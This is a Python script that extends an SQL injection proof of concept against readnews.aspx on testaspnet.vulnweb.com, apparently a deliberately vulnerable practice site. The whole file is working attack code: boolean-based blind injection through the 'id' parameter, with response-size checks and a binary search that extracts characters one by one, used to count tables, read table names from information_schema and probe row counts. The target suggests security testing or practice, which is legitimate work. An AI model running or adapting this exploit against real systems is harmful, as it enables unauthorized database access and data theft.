#!/usr/bin/env python3
"""Extend the PoC: prove access to schema objects (table names). Read-only."""
import time, urllib.parse, urllib.request

BASE = "http://testaspnet.vulnweb.com/readnews.aspx"
PAUSE = 0.4

def size(p):
    try:
        with urllib.request.urlopen("%s?id=%s" % (BASE, urllib.parse.quote(p)), timeout=25) as r:
            return len(r.read())
    except Exception:
        return -1

def is_true(c):
    p = "(SELECT (CASE WHEN (%s) THEN 1 ELSE (SELECT 8760 UNION SELECT 6081) END))" % c
    v = size(p) >= 5000
    time.sleep(PAUSE)
    return v

def extract(expr, max_len=30):
    out = ""
    for pos in range(1, max_len+1):
        if not is_true("ASCII(SUBSTRING((%s),%d,1))>0" % (expr,pos)):
            break
        lo,hi = 32,126
        while lo < hi:
            mid = (lo+hi)//2
            if is_true("ASCII(SUBSTRING((%s),%d,1))>%d" % (expr,pos,mid)): lo = mid+1
            else: hi = mid
        out += chr(lo); print(out[-1], end='', flush=True)
    print()
    return out

# count user tables, then name the first few
print("[*] counting user tables in current DB")
for n in range(1, 40):
    if not is_true("(SELECT COUNT(*) FROM information_schema.tables WHERE table_type='BASE TABLE')>=%d" % n):
        total = n-1
        break
else:
    total = 39
print("[+] base tables >= %d" % total)

print("[*] extracting first 4 table names (by ordinal position)")
for i in range(1, 5):
    name = extract("(SELECT TOP 1 table_name FROM (SELECT table_name, ROW_NUMBER() OVER (ORDER BY table_name) rn FROM information_schema.tables WHERE table_type='BASE TABLE') t WHERE rn=%d)" % i, 25)
    print("    table[%d] = %r" % (i, name))

print("[*] row count of the first table")
first = extract("(SELECT TOP 1 table_name FROM information_schema.tables WHERE table_type='BASE TABLE' ORDER BY table_name)", 25)
print("    probing count for %r" % first)
for n in (1, 5, 10, 50, 100, 500, 1000):
    ok = is_true("(SELECT COUNT(*) FROM [%s])>=%d" % (first, n))
    print("      count >= %-5d : %s" % (n, ok))
